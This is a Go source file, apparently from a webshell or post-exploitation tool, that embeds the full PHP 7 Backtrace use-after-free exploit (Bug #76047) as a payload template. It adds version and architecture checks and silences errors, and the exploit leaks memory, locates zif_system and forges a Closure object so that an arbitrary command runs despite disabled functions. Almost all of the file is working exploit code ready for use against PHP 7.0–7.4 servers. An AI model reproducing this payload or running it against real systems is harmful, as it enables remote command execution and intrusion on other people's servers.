package bypass

import "strings"

// btUAFTemplate 是 mm0r1 的 PHP 7 Backtrace UAF 利用（Bug #76047）：
// debug_backtrace() / Exception::getTrace() 返回已释放变量的引用，制造 UAF 后泄漏
// PHP 堆与二进制基址，定位 zif_system 并伪造 Closure 对象执行命令。
// 影响：PHP 7.0 ~ 7.4（7.3.15 / 7.4.3 已修复）。外层 BuildPayloadWith 已把命令解到 $c。
const btUAFTemplate = `pwn($c);

function pwn($cmd) {
    global $abc, $helper, $backtrace;

    class Vuln {
        public $a;
        public function __destruct() {
            global $backtrace;
            unset($this->a);
            $backtrace = (new Exception)->getTrace();
            if(!isset($backtrace[1]['args'])) {
                $backtrace = debug_backtrace();
            }
        }
    }

    class Helper {
        public $a, $b, $c, $d;
    }

    function str2ptr(&$str, $p = 0, $s = 8) {
        $address = 0;
        for($j = $s-1; $j >= 0; $j--) {
            $address <<= 8;
            $address |= ord($str[$p+$j]);
        }
        return $address;
    }

    function ptr2str($ptr, $m = 8) {
        $out = "";
        for ($i=0; $i < $m; $i++) {
            $out .= chr($ptr & 0xff);
            $ptr >>= 8;
        }
        return $out;
    }

    function write(&$str, $p, $v, $n = 8) {
        $i = 0;
        for($i = 0; $i < $n; $i++) {
            $str[$p + $i] = chr($v & 0xff);
            $v >>= 8;
        }
    }

    function leak($addr, $p = 0, $s = 8) {
        global $abc, $helper;
        write($abc, 0x68, $addr + $p - 0x10);
        $leak = strlen($helper->a);
        if($s != 8) { $leak %= 2 << ($s * 8) - 1; }
        return $leak;
    }

    function parse_elf($base) {
        $e_type = leak($base, 0x10, 2);

        $e_phoff = leak($base, 0x20);
        $e_phentsize = leak($base, 0x36, 2);
        $e_phnum = leak($base, 0x38, 2);

        for($i = 0; $i < $e_phnum; $i++) {
            $header = $base + $e_phoff + $i * $e_phentsize;
            $p_type  = leak($header, 0, 4);
            $p_flags = leak($header, 4, 4);
            $p_vaddr = leak($header, 0x10);
            $p_memsz = leak($header, 0x28);

            if($p_type == 1 && $p_flags == 6) {
                $data_addr = $e_type == 2 ? $p_vaddr : $base + $p_vaddr;
                $data_size = $p_memsz;
            } else if($p_type == 1 && $p_flags == 5) {
                $text_size = $p_memsz;
            }
        }

        if(!$data_addr || !$text_size || !$data_size)
            return false;

        return [$data_addr, $text_size, $data_size];
    }

    function get_basic_funcs($base, $elf) {
        list($data_addr, $text_size, $data_size) = $elf;
        for($i = 0; $i < $data_size / 8; $i++) {
            $leak = leak($data_addr, $i * 8);
            if($leak - $base > 0 && $leak - $base < $data_addr - $base) {
                $deref = leak($leak);
                if($deref != 0x746e6174736e6f63)
                    continue;
            } else continue;

            $leak = leak($data_addr, ($i + 4) * 8);
            if($leak - $base > 0 && $leak - $base < $data_addr - $base) {
                $deref = leak($leak);
                if($deref != 0x786568326e6962)
                    continue;
            } else continue;

            return $data_addr + $i * 8;
        }
    }

    function get_binary_base($binary_leak) {
        $base = 0;
        $start = $binary_leak & 0xfffffffffffff000;
        for($i = 0; $i < 0x1000; $i++) {
            $addr = $start - 0x1000 * $i;
            $leak = leak($addr, 0, 7);
            if($leak == 0x10102464c457f) {
                return $addr;
            }
        }
    }

    function get_system($basic_funcs) {
        $addr = $basic_funcs;
        do {
            $f_entry = leak($addr);
            $f_name = leak($f_entry, 0, 6);

            if($f_name == 0x6d6574737973) {
                return leak($addr + 8);
            }
            $addr += 0x20;
        } while($f_entry != 0);
        return false;
    }

    function trigger_uaf($arg) {
        $arg = str_shuffle(str_repeat('A', 79));
        $vuln = new Vuln();
        $vuln->a = $arg;
    }

    if(stristr(PHP_OS, 'WIN')) {
        die('ASPARTAME_BTUAF_FAIL: *nix only');
    }

    $n_alloc = 10;
    $contiguous = [];
    for($i = 0; $i < $n_alloc; $i++)
        $contiguous[] = str_shuffle(str_repeat('A', 79));

    trigger_uaf('x');
    $abc = $backtrace[1]['args'][0];

    $helper = new Helper;
    $helper->b = function ($x) { };

    if(strlen($abc) == 79 || strlen($abc) == 0) {
        die('ASPARTAME_BTUAF_FAIL: UAF failed');
    }

    $closure_handlers = str2ptr($abc, 0);
    $php_heap = str2ptr($abc, 0x58);
    $abc_addr = $php_heap - 0xc8;

    write($abc, 0x60, 2);
    write($abc, 0x70, 6);

    write($abc, 0x10, $abc_addr + 0x60);
    write($abc, 0x18, 0xa);

    $closure_obj = str2ptr($abc, 0x20);

    $binary_leak = leak($closure_handlers, 8);
    if(!($base = get_binary_base($binary_leak))) {
        die('ASPARTAME_BTUAF_FAIL: cannot determine binary base');
    }

    if(!($elf = parse_elf($base))) {
        die('ASPARTAME_BTUAF_FAIL: cannot parse ELF header');
    }

    if(!($basic_funcs = get_basic_funcs($base, $elf))) {
        die('ASPARTAME_BTUAF_FAIL: cannot get basic_functions');
    }

    if(!($zif_system = get_system($basic_funcs))) {
        die('ASPARTAME_BTUAF_FAIL: cannot get zif_system');
    }

    $fake_obj_offset = 0xd0;
    for($i = 0; $i < 0x110; $i += 8) {
        write($abc, $fake_obj_offset + $i, leak($closure_obj, $i));
    }

    write($abc, 0x20, $abc_addr + $fake_obj_offset);
    write($abc, 0xd0 + 0x38, 1, 4);
    write($abc, 0xd0 + 0x68, $zif_system);

    ($helper->b)($cmd);
    exit();
}
`

// btUAFPayload 生成 Backtrace UAF payload。外层已声明 __asp_f 守卫并把命令解到 $c，
// 这里先做版本/架构/依赖检查，任一不满足时回显 NO_BTUAF_*。
func btUAFPayload() string {
	return "if(PHP_VERSION_ID<70000||PHP_VERSION_ID>=70500){echo 'NO_BTUAF_VER';exit;}" +
		"if(PHP_VERSION_ID>=70300&&PHP_VERSION_ID<70400&&PHP_VERSION_ID>=70315){echo 'NO_BTUAF_VER';exit;}" +
		"if(PHP_VERSION_ID>=70400&&PHP_VERSION_ID>=70403){echo 'NO_BTUAF_VER';exit;}" +
		"if(PHP_INT_SIZE!==8){echo 'NO_BTUAF_ARCH';exit;}" +
		"if(!__asp_f('debug_backtrace')||!__asp_f('str_shuffle')||!__asp_f('str_repeat')||!__asp_f('strlen')||!__asp_f('stristr')||!__asp_f('chr')||!__asp_f('ord')){echo 'NO_BTUAF_FN';exit;}" +
		"if(__asp_f('error_reporting')){@error_reporting(0);}" +
		"if(__asp_f('ini_set')){@ini_set('display_errors','0');}" +
		strings.TrimSpace(btUAFTemplate)
}
